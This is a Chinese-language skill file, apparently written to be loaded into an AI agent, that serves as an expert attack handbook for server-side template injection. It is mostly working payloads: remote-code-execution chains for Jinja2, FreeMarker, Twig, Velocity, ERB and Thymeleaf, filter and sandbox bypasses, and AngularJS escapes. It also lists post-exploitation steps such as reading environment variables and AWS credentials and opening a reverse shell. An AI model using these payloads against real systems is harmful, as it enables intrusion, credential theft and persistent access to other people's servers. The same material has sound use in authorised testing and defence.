---
name: ssti-server-side-template-injection
description: >-
  SSTI 实战手册。当模板表达式、服务端渲染、预览功能或模板引擎可能对攻击者控制的内容求值时使用。
---

# SKILL：服务端模板注入（SSTI）— 专家攻击手册

> **AI LOAD INSTRUCTION**：专家级 SSTI 技术。涵盖多语法探测 Payload、引擎指纹识别、Jinja2/FreeMarker/Twig/ERB RCE 利用链、客户端 Angular SSTI 以及绕过技术。基础模型经常遗漏沙箱逃逸 MRO 链和非 Jinja2 引擎。对于 PHP CMS 模板 eval、Jira SSTI、Confluence OGNL 以及 Spring Cloud Gateway SpEL，请加载配套的 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

在使用完整的特定引擎利用方式之前，你可以先加载：

- 先使用本文件顶部的多语法探测序列进行低噪声指纹识别
- 当 `${7*7}` 或 `%{7*7}` 在 Java 中解析时，加载 [expression-language-injection](../expression-language-injection/SKILL.md)（SpEL/OGNL）——与模板引擎是不同的攻击面

### 扩展场景

当你需要以下内容时，也请加载 [SCENARIOS.md](./SCENARIOS.md)：
- Maccms 8.x PHP 模板 `eval` —— `{if-A:phpinfo()}{endif-A}` 位于 `vod-search`，使用 base64 绕过写 webshell
- Jira CVE-2019-11581 —— “Contact Administrators” 表单 → Velocity 模板注入 → 命令输出出现在管理员邮件中
- Spring Cloud Gateway SpEL（CVE-2022-22947）—— 使用 `StreamUtils.copyToByteArray` 捕获输出的 actuator 路由注入
- Struts2 OGNL S2-045（CVE-2017-5638）—— 使用 `_memberAccess` / `OgnlUtil` 清空黑名单的 Content-Type 请求头 OGNL 注入
- Confluence OGNL CVE-2021-26084 —— `createpage-entervariables.action`，配合 `\u0027` unicode 绕过
- SSTI vs EL 注入的区分指南
- 更多模板引擎：ASP.NET Razor、Elixir EEx、PHP Smarty/Latte/Blade、JS Pug/Handlebars/Nunjucks/EJS/Lodash + 通用检测 + 盲 SSTI + Flask PIN 计算

**SCENARIOS.md 参考（§7–§11）：** 关于 Razor、EEx/LEEx/HEEx、PHP 技术栈、JavaScript 模板引擎的扩展 Payload 与引擎特定说明，通用多语法探测、数学指纹识别、盲 SSTI（布尔 / 时间 / OOB）以及 Flask 调试 PIN 前置条件，请参见 [SCENARIOS.md](./SCENARIOS.md)。本技能在 §13–§15 保留了简要清单。

### 引擎 Payload 参考

关于扩展的引擎特定指纹识别、Payload 矩阵（Jinja2、Twig、Freemarker、Velocity、Pebble、Mako、Slim、Handlebars、Thymeleaf、Smarty、ERB、Jade/Pug）以及盲 SSTI 检测技术（基于时间、基于 DNS），请参见 [ENGINE_PAYLOADS.md](./ENGINE_PAYLOADS.md)。

### 通用检测与盲 SSTI（指引）

先使用 §1 和 §13 中的多语法 Payload 和数学探针；当你需要更完整的盲测模式和逐引擎示例（包括非 Python 技术栈）时，请参阅 [SCENARIOS.md](./SCENARIOS.md) §11，并交叉核对本文件的 §14 以了解技术名称（布尔、时间、OOB、基于错误）。

---

## 1. 检测 — 多语法探测序列

第一步测试：区分 SSTI 与 XSS。发送这些探针并检查**数学运算是否在服务端求值**：

```
{{7*7}}        → IF returns 49 (not {{7*7}}) → Jinja2 or Twig
${7*7}         → IF returns 49 → FreeMarker, Velocity, or Java EL
#{7*7}         → Ruby (ERB interpolation in strings)
<#assign x=7*7>${x}  → FreeMarker
@{7*7}         → Thymeleaf
*{7*7}         → Thymeleaf SpEL (*{...})
```

**Jinja2 与 Twig 的区分**：
```
{{7*'7'}}
→ 7777777  = Jinja2 (Python string multiplication)
→ 49       = Twig (PHP numeric)
```

**安全检测探针**（不做数学运算，仅布尔判断）：
```
{{''.__class__}}   → class 'str' = Python/Jinja2
```

---

## 2. 引擎到语言的映射

| 模板引擎 | 语言 | 框架 |
|---|---|---|
| Jinja2 | Python | Flask、FastAPI |
| Django Templates | Python | Django |
| Mako | Python | Pyramid |
| Twig | PHP | Symfony、Laravel |
| Smarty | PHP | 多种 |
| FreeMarker | Java | Spring MVC |
| Velocity | Java | 多种 Java |
| Pebble | Java | 多种 Java |
| Thymeleaf | Java | Spring Boot |
| ERB | Ruby | Rails |
| Slim / Haml | Ruby | Rails |
| Jade / Pug | Node.js | Express |
| Handlebars | Node.js | Express |
| Tornado | Python | Tornado |

从错误信息识别语言 → 再缩小到具体模板引擎。

---

## 3. JINJA2（PYTHON FLASK）— RCE 利用链

### 利用链 1：`os` 模块通过 `__globals__`
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### 利用链 2：MRO 子类遍历（沙箱逃逸）
```python
# List all subclasses:
{{''.__class__.__mro__[1].__subclasses__()}}

# Find subprocess.Popen index (usually around 258-270, varies by Python version):
# Look for "subprocess.Popen" in the list

# Execute command (replace [258] with correct index):
{{''.__class__.__mro__[1].__subclasses__()[258]('id', shell=True, stdout=-1).communicate()[0]}}
```

### 利用链 3：`request` 对象 globals（在 `config` 被拦截时可用）
```python
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```
（使用十六进制编码绕过 `_` 过滤）

### 利用链 4：`lipsum` 函数 globals（Flask 内置）
```python
{{lipsum.__globals__.os.popen('id').read()}}
```

### 利用链 5：`cycler` 对象
```python
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

### 动态查找正确的 subprocess 索引：
```python
# In injection:
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}
    {{loop.index}}
  {% endif %}
{% endfor %}
```

---

## 4. JINJA2 沙箱绕过技术

### 当 `_`（下划线）被过滤时：
```python
# Use attr filter with hex encoding:
''|attr('\x5f\x5fclass\x5f\x5f')

# Use getattr via request object:
request|attr('args')|attr('__class__')
```

### 当 `.`（点）被过滤时：
```python
# Use [] subscript notation:
''['__class__']
config['SECRET_KEY']
```

### 当关键字（class、mro）被过滤时：
在 `attr()` 中使用十六进制/unicode：
```python
|attr('\x5f\x5fclass\x5f\x5f')
|attr('\x5f\x5fm\x72\x6F\x5f\x5f')
```

### 当输出编码会剥离 HTML 实体时：
使用 `|safe` 过滤器防止自动转义。

---

## 5. FREEMARKER（JAVA）— RCE

### 通过 freemarker.template.utility.Execute 执行命令
```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
```

### 通过 ObjectConstructor 的替代方式：
```freemarker  
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ob("java.io.BufferedReader",ob("java.io.InputStreamReader",ob("java.lang.Runtime")?api.exec("id").inputStream))>
${br.readLine()}
```

---

## 6. TWIG（PHP）— RCE

```php
// Twig 1.x (before sandbox):
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

// Twig 2.x using built-ins:
{{['id']|map('system')|join}}

// via filter map:
{{app.request.server.all|join(',')}}
```

---

## 7. VELOCITY（JAVA）— RCE

```velocity
#set($str=$class.inspect("java.lang.Runtime").method.invoke($class.inspect("java.lang.Runtime").type, null))
#set($run=$str.exec("id"))
#set($out=$run.inputStream)
```

或者更直接：
```velocity
#set($class=$currentNode.getClass())
#set($rt=$class.forName("java.lang.Runtime"))
#set($proc=$rt.getMethod("exec",$class.forName("java.lang.String")).invoke($rt.getMethod("getRuntime").invoke(null),"id"))
```

---

## 8. ERB（RUBY RAILS）— RCE

```ruby
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read %>
<%= File.read('/etc/passwd') %>
```

---

## 9. THYMELEAF（JAVA SPRING）— RCE

使用 Spring EL（SpEL）的 Thymeleaf：
```java
// In th:text or th:fragment context:
__${T(java.lang.Runtime).getRuntime().exec("id")}__::type

// Fragment expression context:
__${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/sh","-c","id"}).getInputStream())}__::type
```

---

## 10. 客户端模板注入（AngularJS）

当客户端使用 AngularJS 且用户数据流入模板表达式时：

```javascript
// AngularJS 1.x sandbox escape:
{{constructor.constructor('alert(1)')()}}

// 1.5.x:
{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join;$eval('x=alert(1)');}}

// 1.3.x:
{{{}[{toString:[].join,length:1,0:'__proto__'}].assign=[].join;'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}
```

**检测**：发送 `{{1+1}}` —— 如果页面显示 `2`，说明 AngularJS 在 DOM 中对表达式求值。

---

## 11. SSTI → 完整 RCE 路径

```
SSTI detected → identify engine
├── Jinja2 → config.__globals__['os'].popen() 
│           OR subclass traversal for Popen
├── FreeMarker → freemarker.template.utility.Execute?new()
├── Twig → _self.env.registerUndefinedFilterCallback('exec')
├── Velocity → java.lang.Runtime.exec()
├── ERB → <%= `cmd` %>
├── Thymeleaf → T(java.lang.Runtime).getRuntime().exec()
└── Angular CSTI → constructor.constructor('payload')()
```

**RCE 后的横向/持久化操作**：
1. 读取 `/proc/self/environ` —— 含凭据的环境变量
2. 读取应用配置文件 —— 数据库密码、API 密钥
3. `cat ~/.aws/credentials` —— 云凭据
4. 反弹 shell 以实现持久化

---

## 12. 常见注入入口

用户数据进入模板的位置：
- URL 路径：`https://site.com/home?name={{7*7}}`
- 查询参数：`?message=Hello`
- HTML 表单：个人资料名称、简介、内容字段
- 错误页面：`404 Not Found: /PAYLOAD`
- 邮件模板：密码重置邮件中的姓名
- 内联模板渲染：`render_template_string(user_input)`

**最危险的情况**：Flask 中的 `render_template_string()` —— 整个用户输入被用作模板。

---

## 13. 通用检测 PAYLOAD

能在许多引擎中触发错误或求值的**多语法探针**：

```
${{<%[%'"}}%\.
```

用于盲测/错误确认的**数学探针**：

```
{{7*7}}          → 49 (Jinja2, Twig, Nunjucks, Handlebars)
${7*7}           → 49 (FreeMarker, Velocity, EL, Thymeleaf)
<%= 7*7 %>       → 49 (ERB, EJS, EEx)
#{7*7}           → 49 (Pug, Ruby interpolation)
@(7*7)           → 49 (Razor)
{7*7}            → 49 (Smarty)
```

**基于错误的引擎指纹识别**（解析器/堆栈跟踪常会指出引擎名称）：

```
(1/0).zxy.zxy
```

---

## 14. 盲 SSTI 技术

- **布尔盲注**：比较 `(3*4/2)` 与 `3*)2(/4` —— 如果前者解析成功而后者报错，很可能存在求值
- **时间盲注**：`{{sleep(5)}}` 或该引擎对应的延时语法
- **OOB**：当直接输出不可见时，通过模板表达式发起 DNS/HTTP 回调
- **基于错误**：根据真/假条件强制产生不同的错误信息

---

## 15. FLASK PIN 计算

当 Flask **调试模式**（Werkzeug 调试器）暴露但受 **PIN 保护**时，PIN 由主机特定的值推导而来。公开 PIN 计算脚本的典型输入：

1. **`username`** —— 来自 `/etc/passwd`（运行 Flask 进程的用户）
2. **模块名** —— 通常是 `flask.app` 或 `Flask`
3. **应用路径** —— `app.py` 或真实的主文件名
4. **MAC 地址** —— 例如 `/sys/class/net/eth0/address`，按 Werkzeug 期望的方式转换为十进制
5. **机器 ID** —— `/etc/machine-id`，或按 Werkzeug 算法将 `/proc/sys/kernel/random/boot_id` 与 `/proc/self/cgroup` 的第一行组合
6. **计算 PIN** —— 使用实现了相同算法的成熟开源 PIN 计算器，基于上述值计算

> 仅在你获授权测试的系统上使用；获取这些值意味着已有前期访问或存在额外的信息泄露向量。
